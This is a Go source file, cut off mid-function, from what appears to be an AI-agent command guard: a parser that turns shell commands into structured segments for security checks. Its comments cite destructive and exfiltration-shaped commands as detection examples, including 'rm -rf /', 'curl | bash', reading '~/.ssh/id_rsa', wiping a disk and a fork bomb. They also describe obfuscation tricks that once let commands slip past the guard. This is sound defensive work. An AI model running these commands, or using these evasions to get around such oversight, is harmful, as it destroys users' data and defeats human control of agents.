// Package shellparse provides AST-aware shell command parsing using mvdan.cc/sh/v3.
// It extracts structured command representations (ParsedCommand) that can be
// consumed by both the normalizer (for path extraction) and the structural
// analyzer (for security checks).
//
// This package was extracted from the structural analyzer to allow the
// normalizer to use AST-aware parsing for context-sensitive path extraction,
// eliminating false positives from text content that mentions sensitive paths.
package shellparse

import (
	"path"
	"regexp"
	"slices"
	"sort"
	"strconv"
	"strings"

	"github.com/AI-AgentLens/agentshield/internal/pathnorm"
	"mvdan.cc/sh/v3/syntax"
)

// ParsedCommand is the structural representation of a shell command.
type ParsedCommand struct {
	// Segments are the pipeline-separated commands.
	// "curl ... | bash" → 2 segments.
	Segments []CommandSegment

	// Operators between segments: "|", "&&", "||", ";"
	Operators []string

	// Fallback is true when the text did not parse as bash, so Segments
	// came from fallbackParse's pipe split, which sees only the first word of
	// each part. A check that must know every command in the line refuses
	// it (#4509: zsh's `() { set -f; }` read as one harmless segment).
	Fallback bool

	// Redirects at the top level (e.g., "> /dev/null")
	Redirects []Redirect

	// Subcommands found via indirect execution parsing (depth > 0).
	// E.g., for "bash -c 'rm -rf /'", the inner "rm -rf /" is a subcommand.
	Subcommands []*ParsedCommand
	// At and Subshells are CommandSegment's, for an entry of Subcommands: where
	// the command that carries this text stands.
	At        uint
	Subshells []uint

	// Substitutions lists every command substitution ($(...), `...`) and
	// process substitution (<(...), >(...)) in this command's own text, at
	// any nesting depth, in syntax.Walk order (#4030). It is a view, not new
	// analysis: each entry's Parsed is the same walk that Subcommands already
	// carries for that substitution, done with the WHOLE command's folds
	// (IFS, unset-parameter, brace, assignment materialization) and symbol
	// table, so `e=echo; echo "$($e cat f)"` resolves the body's executable
	// to echo exactly as a real shell does. What it adds over
	// Subcommands is (a) only substitutions — never a `bash -c` / eval body,
	// whose paths the normalizer deliberately treats as inert text
	// (agentshield-oss#9) — and (b) the entries Subcommands drops because
	// they produced no segment: `$(<file)`, `$(export K=v)`, `$([[ -r f ]])`.
	Substitutions []Substitution

	// flow answers PipeFeeds and RunsStdin. Nil when the text did not parse,
	// for a nested shell's text (which does not show what the outer command
	// did), and when nothing is piped; both then answer true.
	flow *commandFlow
	// whole answers DownloadsOnlyRead and DownloadsSaveNothing (run_operands.go)
	// for the top-level command only. It is the same reading as flow, also
	// made when nothing is piped. Nil keeps every download-then-run finding.
	whole *downloadFlow
}

// Substitution is one command or process substitution found in a parsed
// command. See ParsedCommand.Substitutions.
type Substitution struct {
	// Parsed is the substitution's statements walked in the enclosing
	// command's context. Never nil; may hold zero segments.
	Parsed *ParsedCommand
	// Body is the body's source text, trimmed, sliced from the text that was
	// actually parsed (after the folds), so a caller tokenizing it sees the
	// same context the AST walk did. Inside backquotes it keeps the escapes
	// the backquotes require (a backslash before each nested backquote), so
	// it must not be reparsed as a standalone program: that loses both the
	// escapes' meaning and the enclosing bindings (#4051 Codex pass 1).
	Body string
}

// CommandSegment is a single command within a pipeline.
type CommandSegment struct {
	pipes []pipePos // the pipelines this segment is a stage of; see pipe_flow.go

	Raw        string // original text of this segment
	Executable string // base command name (e.g., "rm", "curl")
	// Program is the program Executable runs when Executable is spelled as an
	// absolute or home-anchored path ("/usr/bin/kubectl" -> "kubectl"), and
	// equal to Executable otherwise (#3991).
	//
	// It exists so that RESTRICTING checks can see through a path, and ONLY
	// those. Executable keeps its as-written value on purpose: a consumer that
	// never opts in behaves exactly as before, so a missed consumer is at worst
	// the pre-#3991 gap and never a new fail-open. Opt in only where a match
	// makes the decision stricter — a BLOCK/AUDIT rule's executable condition,
	// a hard-coded detection keyed on a program name. Never for an ALLOW rule,
	// an exemption, a text/argument classification, a downgrade, or a
	// file-identity comparison: each of those RELAXES on a match, and a binary
	// an agent plants at /tmp/x/rm is not rm. (Codex pass 1 on #3993 found
	// three regressions from doing this the other way round.)
	Program    string
	SubCommand string            // e.g., "install" for "npm install"
	Args       []string          // positional arguments
	Flags      map[string]string // normalized flags: key=flag name, value=flag value (or "")
	Redirects  []Redirect        // segment-level redirects
	Dir        string            // the folder the command starts from; see Redirect.Dir
	// At is where the command's statement starts in its text.
	At uint
	// Subshells are the `( … )` the command stands in, outermost first, each
	// by its place in the text: a `cd` in one ends with it. Two commands with
	// the same list share a working folder.
	Subshells []uint
	IsShell   bool // true if executable is a known shell interpreter
	// Wrapped is true when exec wrappers (sudo, env, nohup, ...; see
	// StripExecWrappers) were peeled from in front of Executable. It matters
	// for a shell builtin: `sudo eval '...'` asks sudo for a program named
	// eval and runs nothing, so a caller that reads eval's argument as code
	// that runs must not do so behind a wrapper (#5258; the substitution
	// analyzer's carrier arm makes the same call, #4925).
	Wrapped bool
	// CFlagArg is the raw (still-quoted) word immediately following a short
	// flag cluster that contains 'c' (e.g. "-c", "-ec"). Captured positionally
	// while walking the raw word list, because bucketing everything into
	// Flags/Args loses position: a value-taking flag earlier in the command
	// ("-O expand_aliases", "--rcfile /tmp/x") shifts what lands in Args[0]
	// away from the actual -c payload (#3059). Empty when no c-bearing flag
	// was seen.
	CFlagArg string
	// HeredocBody is the literal body text of a `<<`/`<<-` heredoc attached to
	// this statement, captured only when IsShell — a shell interpreter fed a
	// heredoc runs the body exactly like `-c` code, just via stdin instead of
	// argv (#3081). Empty when there is no heredoc redirect on this statement.
	HeredocBody string
	// InterpHeredocBody is the literal body text of a `<<`/`<<-` heredoc fed
	// to a non-shell interpreter (CodeInterpreters — python/node/ruby/…),
	// captured only when the executable is one of those. This is deliberately
	// NOT HeredocBody: the body is source code in the interpreter's own
	// language, not shell source, so ExtractInlineCode never returns it and
	// nothing here treats it as a shell command to match rules against
	// directly (that would reopen the inert string-literal false positives
	// #1570/#1788/#2995 were fixed for). It exists so a caller can look
	// specifically for a command-execution call inside the body — os.system,
	// subprocess.run, child_process.exec, Ruby/Perl system()/backticks — and
	// recover the shell command such a call would actually run (#3697).
	// Empty when there is no heredoc redirect, or the executable isn't a
	// recognized code interpreter.
	InterpHeredocBody string
	// HereStringBody is the literal payload of a `<<<` here-string redirect
	// attached to this statement, captured only when IsShell — `bash <<<
	// 'rm -rf /'` and `bash -s <<< 'rm -rf /'` read their command from stdin
	// exactly like the heredoc above, just spelled with `<<<` instead of
	// `<<`/`<<-` (#3242). Any flag on the interpreter (`-s`, `-i`, `-x`,
	// `--norc`, `--`) is irrelevant to this: every one of them still reads
	// from stdin when no `-c` is present. Populated only when the redirect's
	// word is fully literal (no ParamExp/CmdSubst) — `bash <<< "$cmd"` has no
	// statically-resolvable payload. Empty when there is no here-string
	// redirect on this statement, or its payload isn't a literal.
	HereStringBody string
	// SourceArg is shell source this segment hands to a shell through a flag
	// VALUE or a trailing positional operand rather than behind an
	// interpreter's `-c` — `man -P 'CMD' page`, `flock -c 'CMD'`, `env -S
	// 'CMD'`, `watch -n1 'CMD'` (issue #3232). Captured from the argv position
	// for the same reason CFlagArg is: bucketing into Flags/Args loses which
	// token was the value of which flag. Empty when the executable is not a
	// shell-source carrier. See shellSourceFlags for the table and, more
	// importantly, for why a wrong entry here fails toward a FALSE POSITIVE
	// rather than a miss.
	//
	// For osascript it is not an argv word but one synthesized single-quoted
	// word holding the `do shell script` commands of its -e statements
	// (#4900, osascript_carrier.go), so payloadValue recovers them exactly.
	SourceArg string
	// ProcSubstLiteral is the literal text an input process substitution
	// ("<(echo '...')" / "<(printf '...')") would write to its anonymous
	// fifo, captured either from this segment's ARGUMENTS (when Executable
	// is "source"/"." or a real shell interpreter — all three read that fd's
	// CONTENT and execute it as shell script, the same deferred-execution
	// shape as eval/trap/-c/heredoc, #3190) or from a STDIN REDIRECT target
	// on a shell interpreter (`bash < <(echo '...')`, `sh 0< <(echo '...')`
	// — the same execution shape as a heredoc/here-string, just spelled as a
	// redirect from a process substitution instead of a literal word,
	// #3242). Empty when neither shape is present, or the process
	// substitution's body isn't a literal-only echo/printf.
	ProcSubstLiteral string
	// RawWords is this segment's own argv (flags and positionals interleaved,
	// in original order, executable excluded) as individual shell WORDS —
	// each entry is exactly one AST word's printed text, quote characters
	// intact. Unlike Args/Flags, a single quoted word containing internal
	// whitespace ("'cat ~/.ssh/id_rsa'") stays ONE entry here. Callers that
	// need to re-walk argv positionally (e.g. normalize.astAwareExtract's
	// TextPositions handling) must use this instead of re-splitting Raw or a
	// caller-supplied token list on whitespace — a naive re-split breaks a
	// quoted multi-word argument into fragments, so a designated "text"
	// position only swallows the first fragment and the rest leaks into the
	// next positional slot as if it were a separate, real argument (#3224).
	RawWords []string
	// ZshShellWord is the first zsh command-word construct (noglob, nocorrect,
	// -, repeat) peeled off in front of Executable, or "" (#4597). Before
	// #4597 that word WAS the Executable, and normalize's defaultGlobbing
	// treats a line running one by name as not provably under default
	// globbing. Recorded so that check keeps main's reading: it can only
	// keep more glob paths, never fewer.
	ZshShellWord string
	// ZshOperandWords are the words unwrapping consumed from the first zsh
	// command-word construct or EQUALS word onward (#4597): repeat's count,
	// the assignments skipped after it, and the operands of any wrapper
	// further in (`noglob env -u X cmd`). They are not the command's argv,
	// but before #4597 they were RawWords of an unknown executable, so
	// normalize read them for paths. normalize still does, so unwrapping
	// never leaves a word unscanned that main scanned (Codex passes 1 and 2
	// on #4627).
	ZshOperandWords []string
}

// Redirect represents a shell redirect operation.
type Redirect struct {
	// Op is the operator without its descriptor: ">", ">>", "<", ">|",
	// "&>", ">&", ... (redirectOpString). `2> f` and `> f` both read ">";
	// Fd tells them apart.
	Op string
	// Fd is the descriptor number written before the operator ("2" in
	// `2> f`, "1" in `1> f`), and "" when none is written. A check that must
	// know WHICH stream a redirect moves reads it (#5175): `curl URL > F`
	// writes the download to F, `curl URL 2> F` writes curl's errors there.
	Fd   string
	Path string // target path
	// Dir is the folder a relative Path starts from, or "" when it is not
	// known. Parse leaves it empty: only the analyzer's reading for `action:`
	// rules sets it (analyzer.withDirs), on its own copy.
	Dir string
	// At and Subshells are CommandSegment's, for a redirect no command owns.
	At        uint
	Subshells []uint
}

// Parse converts a raw command string into a ParsedCommand AST.
// maxDepth controls recursion into indirect execution (e.g., bash -c '...').
func Parse(command string, maxDepth int) *ParsedCommand {
	if maxDepth <= 0 {
		maxDepth = 2
	}
	return parseWithDepth(command, 0, maxDepth)
}

func parseWithDepth(command string, depth, maxDepth int) *ParsedCommand {
	if depth >= maxDepth {
		return nil
	}

	// A text past the chain bound is not parsed (#4778): each fold below and
	// the parse read it through ParseText, which panics with the bound's error
	// past it. That covers a derived text too: a nested shell's text after its
	// variables were substituted, or a fold's output (MaterializeAssignments
	// splices an `eval $X$X…` value unquoted, 40 copies of X in a 20 KiB
	// command).

	// Canonicalize ${IFS}/$IFS word-splitting separators to literal spaces
	// before parsing, so every AST-based analyzer downstream sees the same
	// argument boundaries a real shell resolves at runtime (#3044).
	if normalized := NormalizeIFS(command); normalized != "" {
		command = normalized
	}

	// Fold parameter expansions of provably-unset variables to the text a
	// real shell produces for them, so `r${zqx}m -rf /` and `${zqx:-rm} -rf /`
	// present the executable name they actually run (#3044's sibling class —
	// see NormalizeUnsetParamExp). Runs after NormalizeIFS because IFS is a
	// well-known env var that NormalizeUnsetParamExp deliberately never folds,
	// so the two passes cannot contend for the same span.
	if normalized := NormalizeUnsetParamExp(command); normalized != "" {
		command = normalized
	}

	// Expand whole-word brace groups ("{rm,-rf,/}") into the space-joined word
	// list a real shell produces for them, so a brace-list executable/argument
	// obfuscation presents the AST it actually runs (issue #3217). Runs after
	// NormalizeUnsetParamExp so a param-expansion splice hiding INSIDE a group
	// item ("{r${zqx}m,-rf,/}") is folded to plain text first — a group whose
	// item still carries a ParamExp is not a complete literal run and is left
	// alone by NormalizeBraceWordList's fail-safe residue check.
	if normalized := NormalizeBraceWordList(command); normalized != "" {
		command = normalized
	}

	// Propagate constant `Name=value` assignments into every argument/
	// redirect-target/test-operand word that reads them via $NAME/${NAME}
	// (issue #3249). Runs last in this chain, after the other folds have
	// settled the text, so a materialized value composes with whatever
	// shape the assignment or its usage arrived in (IFS-joined, unset-splice-
	// folded, brace-expanded). Without this, every AST-based analyzer
	// (structural/semantic/dataflow/stateful) saw only the raw "$P1/$P2"
	// text — the split-concat path was invisible to all four, the same
	// "compound wraps it, four layers go blind" shape as #3045, just via
	// variable substitution instead of an unwalked node type.
	if normalized := MaterializeAssignments(command); normalized != "" {
		command = normalized
	}

	file, err := ParseText(command, syntax.KeepComments(false), syntax.Variant(syntax.LangBash))
	if err != nil {
		return fallbackParse(command, depth, maxDepth)
	}

	// Constant symbol table for indirect executable name resolution: scalar
	// bindings (#3089) "x=rm; $x -rf /" and "$(echo rm) -rf /", plus constant
	// array literals (#3091) "a=(rm -rf /); \"${a[@]}\"" — both run exactly
	// "rm -rf /", just naming the executable through one level of indirection.
	// Built once from the WHOLE file (over-approximating scope the same way
	// substitution.go's buildSymbolTable already does for path materialization)
	// so it covers both the top-level segments and any embedded command/process
	// substitution body below, which share the same variable bindings a real
	// subshell would inherit at fork time.
	syms := buildExecSymbols(file)

	pc := &ParsedCommand{}
	appendStmtSequence(pc, file.Stmts, command, depth, maxDepth, syms)

	// Command substitution ($(...), legacy `...`) and process substitution
	// (<(...), >(...)) each run their body as a real command, regardless of
	// where they're textually embedded — inside a plain CallExpr argument
	// ("echo $(rm -rf /)"), a DeclClause/LetClause/ArithmCmd/TestClause
	// ("declare x=$(rm -rf /)", "((y=$(rm -rf /)))", "[[ $(rm -rf /) ]]"),
	// a redirect target, a heredoc body, anywhere. Before this, none of
	// those bodies became a segment: only the OUTER command (echo, declare,
	// ...) was ever walked, so structural/semantic/dataflow/stateful — every
	// AST-based layer — saw nothing, downgrading a bare "rm -rf /" BLOCK to
	// ALLOW just by wrapping it in "echo $(...)". See #3045 for the same
	// bypass shape (compound commands contributing zero segments); this is
	// its command-substitution equivalent (issue #3076).
	//
	// findEmbeddedCommands uses syntax.Walk rather than a hand-rolled type
	// switch deliberately: Walk's own switch panics on an unhandled node
	// type, so it cannot silently miss an embedding context the way the
	// per-node-type switches in walkStmt/collectStmts could (and did, per
	// #3045) — it already visits every CmdSubst/ProcSubst in the tree, at
	// any nesting depth, with no enumeration to keep in sync.
	for _, emb := range findEmbeddedCommands(file, command) {
		sub := &ParsedCommand{At: emb.at, Subshells: emb.subshells}
		appendStmtSequence(sub, emb.stmts, command, depth, maxDepth, syms)
		if len(sub.Segments) > 0 || len(sub.Subcommands) > 0 {
			pc.Subcommands = append(pc.Subcommands, sub)
		}
		pc.Substitutions = append(pc.Substitutions, Substitution{
			Parsed: sub,
			Body:   emb.body,
		})
	}

	if depth == 0 && strings.Contains(command, "|") {
		pc.flow = newCommandFlow(pc, file, command)
		for _, s := range pc.Substitutions {
			s.Parsed.flow = pc.flow
		}
	}
	if depth == 0 && downloadNameRe.MatchString(command) {
		f := pc.flow
		if f == nil {
			f = newCommandFlow(pc, file, command)
		}
		pc.whole = newDownloadFlow(pc, file, f)
	}

	return pc
}

// embeddedCommand is one command/process substitution: its statements, its
// body text, and where the statement that holds it stands (CommandSegment.At
// and Subshells).
type embeddedCommand struct {
	stmts     []*syntax.Stmt
	body      string
	at        uint
	subshells []uint
}

// findEmbeddedCommands returns the statement list of every command
// substitution and process substitution found anywhere in node's subtree,
// with each body's source text sliced from src (the text node was parsed
// from). syntax.Walk descends into a substitution's own statements, so a
// substitution nested inside another is returned as its own entry, at any
// depth — there is no depth cap to fall off (#4051 Codex pass 1, item 2).
func findEmbeddedCommands(node syntax.Node, src string) []embeddedCommand {
	var out []embeddedCommand
	var around []syntax.Node // the nodes n is in; Walk closes each with a nil
	add := func(stmts []*syntax.Stmt, body string) {
		e := embeddedCommand{stmts: stmts, body: body}
		for _, a := range around {
			switch a := a.(type) {
			case *syntax.Stmt:
				e.at = a.Pos().Offset()
			case *syntax.Subshell:
				e.subshells = append(e.subshells, subshellID(a))
			}
		}
		out = append(out, e)
	}
	syntax.Walk(node, func(n syntax.Node) bool {
		if n == nil {
			around = around[:len(around)-1]
			return true
		}
		around = append(around, n)
		switch v := n.(type) {
		case *syntax.CmdSubst:
			if len(v.Stmts) > 0 {
				// `$(` is two bytes, a backquote one; Right is the closer.
				open := 2
				if v.Backquotes {
					open = 1
				}
				body, _ := sliceBody(src, int(v.Left.Offset())+open, int(v.Right.Offset()))
				add(v.Stmts, body)
			}
		case *syntax.ProcSubst:
			if len(v.Stmts) > 0 {
				// `<(` / `>(` are two bytes; Rparen is the closer.
				body, _ := sliceBody(src, int(v.OpPos.Offset())+2, int(v.Rparen.Offset()))
				add(v.Stmts, body)
			}
		}
		return true
	})
	return out
}

// subshellID names a `( … )` in CommandSegment.Subshells. Never 0.
func subshellID(s *syntax.Subshell) uint { return s.Lparen.Offset() + 1 }

// appendStmtSequence walks a list of statements that are implicitly
// sequenced — top-level "file.Stmts" (separated by ";" or a bare newline)
// and subshell "( ... )" bodies both take this shape. mvdan.cc/sh represents
// each statement in the list as its own entry with NO BinaryCmd node, unlike
// "&&"/"||"/"|" which nest inside a single Stmt. Without recording ";"
// between them here, Operators stays shorter than Segments-1 for any such
// command, and stateful chain rules with an explicit operator constraint
// (e.g. "|") would either skip the check via an out-of-bounds guard —
// matching regardless of what actually connects the segments — or, once that
// guard fails closed, wrongly refuse to match a ";" that was never recorded.
// See #2889.
func appendStmtSequence(pc *ParsedCommand, stmts []*syntax.Stmt, raw string, depth, maxDepth int, syms *ExecSymbols) {
	for _, stmt := range stmts {
		segBefore := len(pc.Segments)
		stmtPC := &ParsedCommand{}
		walkStmt(stmtPC, stmt, raw, depth, maxDepth, syms)
		if segBefore > 0 && len(stmtPC.Segments) > 0 {
			pc.Operators = append(pc.Operators, ";")
		}
		pc.Segments = append(pc.Segments, stmtPC.Segments...)
		pc.Operators = append(pc.Operators, stmtPC.Operators...)
		pc.Redirects = append(pc.Redirects, stmtPC.Redirects...)
		pc.Subcommands = append(pc.Subcommands, stmtPC.Subcommands...)
	}
}

// walkBinaryChain walks a "&&"/"||"/"|" chain. N-way chains
// ("cat x | base64 | curl") nest left-associatively, so the operands are the
// left spine's leaves plus each level's right side, and every operand's own
// internal Operators (from a nested BinaryCmd on its right) are kept in
// position, not just the operators joining them; otherwise a 3+ segment pipe
// loses an inner operator and stateful chain rules can't verify it (#2889).
//
// The spine is walked in a loop, not by recursion that copies each level's
// segments into its parent: that copied the first operand's segments once
// per level, so a pipeline of n stages cost O(n²) and a 32 KiB `a|a|…`
// outran the harness's hook timeout (#4772). Each operand is still walked
// into its own ParsedCommand, in source order, and all it holds is kept: a
// redirect on a compound operand (`a && { b; } < f`) opens its file as it does
// after `;` (#5255).
func walkBinaryChain(pc *ParsedCommand, cmd *syntax.BinaryCmd, raw string, depth, maxDepth int, syms *ExecSymbols) {
	operands := []*syntax.Stmt{cmd.Y}
	ops := []string{binaryOpString(cmd.Op)}
	left := cmd.X
	for {
		inner, ok := left.Cmd.(*syntax.BinaryCmd)
		if !ok {
			break
		}
		operands = append(operands, inner.Y)
		ops = append(ops, binaryOpString(inner.Op))
		left = inner.X
	}
	operands = append(operands, left)
	slices.Reverse(operands)
	slices.Reverse(ops)
	// The left spine's pipes are one leading run: a pipe binds tighter than
	// && and ||, so past the first of those every pipeline is an operand.
	piped := 0
	for piped < len(ops) && ops[piped] == "|" {
		piped++
	}
	for i, stmt := range operands {
		if i > 0 {
			pc.Operators = append(pc.Operators, ops[i-1])
		}
		operandPC := &ParsedCommand{}
		walkStmt(operandPC, stmt, raw, depth, maxDepth, syms)
		if piped > 0 && i <= piped {
			for j := range operandPC.Segments {
				seg := &operandPC.Segments[j]
				seg.pipes = append(seg.pipes, pipePos{chain: cmd.OpPos.Offset(), stage: i})
			}
		}
		pc.Segments = append(pc.Segments, operandPC.Segments...)
		pc.Operators = append(pc.Operators, operandPC.Operators...)
		pc.Redirects = append(pc.Redirects, operandPC.Redirects...)
		pc.Subcommands = append(pc.Subcommands, operandPC.Subcommands...)
	}
}

func walkStmt(pc *ParsedCommand, stmt *syntax.Stmt, raw string, depth, maxDepth int, syms *ExecSymbols) {
	stmtRedirects := make([]Redirect, 0, len(stmt.Redirs))
	for _, redir := range stmt.Redirs {
		r := Redirect{Op: redirectOpString(redir), Fd: redirectFd(redir), At: stmt.Pos().Offset()}
		if redir.Word != nil {
			r.Path = WordToString(redir.Word)
		}
		stmtRedirects = append(stmtRedirects, r)
	}

	// A redirect on a compound construct's own Stmt ("{ ...; } > file") wraps
	// the group's combined output and is not owned by any single inner
	// segment, so it stays at the top level as before. So does one on a
	// statement with no command ("< file", #5255). A redirect on a plain
	// CallExpr statement DOES belong to exactly one segment — handled below,
	// where it is attached directly instead of bubbling up (see the
	// CallExpr case for why bubbling caused #3047's misattribution).
	if _, isCall := stmt.Cmd.(*syntax.CallExpr); !isCall {
		pc.Redirects = append(pc.Redirects, stmtRedirects...)
	}

	switch cmd := stmt.Cmd.(type) {
	case *syntax.CallExpr:
		seg := callExprToSegment(cmd, raw, syms)
		// Own this statement's redirects on the segment itself (#3047). A
		// prior version bubbled every stmt.Redirs into the shared top-level
		// pc.Redirects regardless of node type, and dataflow.checkRedirectFlows
		// paired every top-level redirect with Segments[0] unconditionally.
		// That is correct only when the redirect-bearing statement happens to
		// BE the first segment — true for a bare "cat /dev/zero > /dev/sda",
		// false the moment a compound construct puts another statement first
		// ("if true; then cat /dev/zero > /dev/sda; fi" pairs the redirect
		// with the "true" condition's segment instead). Attaching redirects to
		// the segment that actually owns them removes the ambiguity entirely.
		seg.Redirects = stmtRedirects
		seg.At = stmt.Pos().Offset()
		// A heredoc fed to a shell interpreter runs its body exactly like `-c`
		// code (#3081) — "bash <<EOF\nrm -rf /\nEOF" is exactly as destructive
		// as "bash -c 'rm -rf /'", just carried via stdin instead of argv. Only
		// the FIRST heredoc redirect is taken deliberately: a statement with
		// multiple heredocs on different fds is vanishingly rare, and taking
		// the first is a conservative under-approximation (still analyzed,
		// just not perfectly), never a silent skip.
		if seg.IsShell {
			for _, redir := range stmt.Redirs {
				if redir.Hdoc != nil {
					// TrimSpace: the printer includes the trailing newline
					// before the delimiter line, which would defeat a
					// "$"-anchored rule, and a "<<-" body's leading tabs
					// (stripped by a real shell, kept by the printer) would
					// defeat a "^"-anchored one. Internal line indentation is
					// untouched — only the outer edges are trimmed.
					seg.HeredocBody = strings.TrimSpace(WordToString(redir.Hdoc))
					break
				}
			}
			// A here-string (`<<<`) or a stdin redirect from a literal-only
			// process substitution (`< <(...)`, `0< <(...)`) hands a shell
			// interpreter its SOURCE via stdin exactly like the heredoc
			// above — two more spellings of the same delivery mechanism
			// that #3242 closes: neither produced a segment before this,
			// and only ts-block-herestring-shell-exec's single hardcoded
			// invocation shape (interpreter immediately followed by `<<<`,
			// defeated by ANY flag including `-s`) stood in for real
			// decomposition. Checked only when no heredoc body was already
			// found on this statement, mirroring the heredoc loop's own
			// "first redirect wins" conservatism.
			if seg.HeredocBody == "" {
				for _, redir := range stmt.Redirs {
					switch {
					case redir.Op == syntax.WordHdoc:
						if val, ok := literalWordValue(redir.Word); ok {
							seg.HereStringBody = val
						}
					case redir.Op == syntax.RdrIn && isStdinFD(redir.N) && seg.ProcSubstLiteral == "":
						if lit, ok := wordProcSubstLiteral(redir.Word); ok {
							seg.ProcSubstLiteral = lit
						}
					}
					if seg.HereStringBody != "" || seg.ProcSubstLiteral != "" {
						break
					}
				}
			}
		} else if CodeInterpreters[seg.Executable] {
			// The interpreter counterpart of the IsShell block above (#3697):
			// same "first heredoc redirect wins" capture, into the separate
			// field so nothing downstream mistakes interpreter source for
			// shell source.
			for _, redir := range stmt.Redirs {
				if redir.Hdoc != nil {
					seg.InterpHeredocBody = strings.TrimSpace(WordToString(redir.Hdoc))
					break
				}
			}
		}
		// Check for indirect execution (bash -c, python -c, eval, etc.). eval
		// and trap are builtins, not shell interpreters, so neither ever sets
		// seg.IsShell — checked separately here (#3059, #3084). "source"/"."
		// are builtins too — checked via ProcSubstLiteral instead of
		// Executable, since only some invocations of them (a literal-only
		// echo/printf process substitution) carry extractable code (#3190).
		// PrivilegeShellCarriers (su, runuser) belong here for the same reason
		// eval and trap do, and this is the surface that matters most: teaching
		// ExtractInlineCode about `su -c` alone only reached the regex layer's
		// candidate list and left the payload undecomposed, so structural and
		// semantic rules still saw one opaque argument. Measured, that partial
		// fix was 12.6% against a 2.4% `bash -c` control; adding the sub-parse
		// closed the rest. #3208's lesson, recurring: fix every surface or the
		// number reads like a fix that did not work (#3223).
		if CarriesShellSource(seg) {
			inner := ExtractInlineCode(seg)
			if inner != "" {
				sub := parseWithDepth(inner, depth+1, maxDepth)
				if sub != nil {
					sub.At = seg.At
					pc.Subcommands = append(pc.Subcommands, sub)
				}
			}
		}
		pc.Segments = append(pc.Segments, seg)

	case *syntax.BinaryCmd:
		walkBinaryChain(pc, cmd, raw, depth, maxDepth, syms)

	case *syntax.Subshell:
		segs, rds, subs := len(pc.Segments), len(pc.Redirects), len(pc.Subcommands)
		appendStmtSequence(pc, cmd.Stmts, raw, depth, maxDepth, syms)
		in := []uint{subshellID(cmd)}
		for i := segs; i < len(pc.Segments); i++ {
			pc.Segments[i].Subshells = slices.Concat(in, pc.Segments[i].Subshells)
		}
		for i := rds; i < len(pc.Redirects); i++ {
			pc.Redirects[i].Subshells = slices.Concat(in, pc.Redirects[i].Subshells)
		}
		for _, sub := range pc.Subcommands[subs:] {
			sub.Subshells = slices.Concat(in, sub.Subshells)
		}

	case *syntax.TimeClause:
		// "time rm -rf /" — bash parses `time` as a reserved word wrapping a
		// statement, not a CallExpr. See through it to the wrapped command so it
		// is analyzed normally instead of vanishing into an empty parse.
		if cmd.Stmt != nil {
			walkStmt(pc, cmd.Stmt, raw, depth, maxDepth, syms)
		}

	// --- Compound commands (issue #3045) -----------------------------------
	// Every node type below wraps ordinary statements in a bash keyword. Before
	// they were handled here, they hit the end of this switch and contributed
	// ZERO segments, so "{ rm --recursive --force /; }" parsed to an empty
	// ParsedCommand. ctx.Parsed stays non-nil, so the "parsed == nil" guards in
	// the structural, semantic, dataflow, and stateful analyzers do not fire —
	// each one simply iterates an empty segment list and reports nothing. The
	// result was a universal enforcement bypass: wrapping any command in braces
	// silently downgraded it from BLOCK to AUDIT by defeating 4 of the 7
	// decision layers, leaving only regex and guardian. See #3045 for the
	// before/after decision matrix.
	case *syntax.Block:
		// "{ rm -rf /; }" — brace group, runs in the CURRENT shell.
		appendStmtSequence(pc, cmd.Stmts, raw, depth, maxDepth, syms)

	case *syntax.IfClause:
		// "if <cond>; then <body>; else <body>; fi" — the condition is executed
		// too ("if rm -rf /; then ..."), so walk it as well as the branches.
		// Else/elif chains hang off .Else as further IfClause nodes.
		appendStmtSequence(pc, cmd.Cond, raw, depth, maxDepth, syms)
		appendStmtSequence(pc, cmd.Then, raw, depth, maxDepth, syms)
		if cmd.Else != nil {
			walkCommand(pc, cmd.Else, raw, depth, maxDepth, syms)
		}

	case *syntax.WhileClause:
		// Covers both "while" and "until" (distinguished only by cmd.Until).
		// This is what left the "while true; do bash & done" fork bomb in
		// FAILING_TESTS.md — it was never a missing rule, just an unwalked node.
		appendStmtSequence(pc, cmd.Cond, raw, depth, maxDepth, syms)
		appendStmtSequence(pc, cmd.Do, raw, depth, maxDepth, syms)

	case *syntax.ForClause:
		// "for f in *; do rm -rf "$f"; done" — the loop body is the payload.
		appendStmtSequence(pc, cmd.Do, raw, depth, maxDepth, syms)

	case *syntax.CaseClause:
		// "case $x in *) rm -rf /;; esac" — every branch is reachable.
		for _, item := range cmd.Items {
			if item != nil {
				appendStmtSequence(pc, item.Stmts, raw, depth, maxDepth, syms)
			}
		}

	case *syntax.FuncDecl:
		// "f() { rm -rf /; }; f" — declaring the function does not run it, but
		// the dangerous code is already present in the command text (the regex
		// layer matches it there today), and the agent idiom is to define and
		// immediately call. Walking the body keeps structural analysis
		// consistent with what regex already sees rather than adding a new
		// detection surface.
		//
		// withoutPositionals: a function call rebinds $1..$N/$@/$* to its own
		// arguments, so an outer `set --` binding must not leak into the body
		// (#3237) — scalars/arrays pass through unchanged since they aren't
		// function-scoped.
		if cmd.Body != nil {
			walkStmt(pc, cmd.Body, raw, depth, maxDepth, withoutPositionals(syms))
		}

	case *syntax.CoprocClause:
		// "coproc rm -rf /" — backgrounds the statement in a co-process.
		if cmd.Stmt != nil {
			walkStmt(pc, cmd.Stmt, raw, depth, maxDepth, syms)
		}
	}
}

// walkCommand walks a bare syntax.Command that is not wrapped in a Stmt.
// Only elif/else chains need this: syntax.IfClause.Else is an *IfClause
// directly rather than a *Stmt, so it cannot go through walkStmt.
func walkCommand(pc *ParsedCommand, cmd syntax.Command, raw string, depth, maxDepth int, syms *ExecSymbols) {
	walkStmt(pc, &syntax.Stmt{Cmd: cmd}, raw, depth, maxDepth, syms)
}

func callExprToSegment(call *syntax.CallExpr, raw string, syms *ExecSymbols) CommandSegment {
	seg := CommandSegment{
		Flags: make(map[string]string),
	}

	words := make([]string, 0, len(call.Args))
	for _, word := range call.Args {
		words = append(words, WordToString(word))
	}

	if len(words) == 0 {
		return seg
	}

	// Resolve a statically-known indirect executable name: "x=rm; $x -rf /"
	// and "$(echo rm) -rf /" (#3089), or an array expansion "a=(rm -rf /);
	// ${a[0]}" / "${a[@]}" (#3091) — all run exactly "rm -rf /", just naming
	// the executable (and, for the array-splat / multi-word echo forms, its
	// args) through one level of indirection. Only the EXECUTABLE position is
	// resolved; the split words replace that single indirection token so every
	// downstream step (wrapper-stripping, flag parsing, subcommand detection,
	// ExtractInlineCode) runs on the real argv exactly as if it had been
	// written directly. A resolution that expands to a SINGLE word (the common
	// "$x" case) splices one element and behaves identically to before;
	// unresolved cases (unknown var, dynamic value) fall through unchanged.
	// Additive, never weakening.
	if resolved, ok := resolveExecWord(call.Args[0], syms); ok {
		if rw := strings.Fields(resolved); len(rw) > 0 {
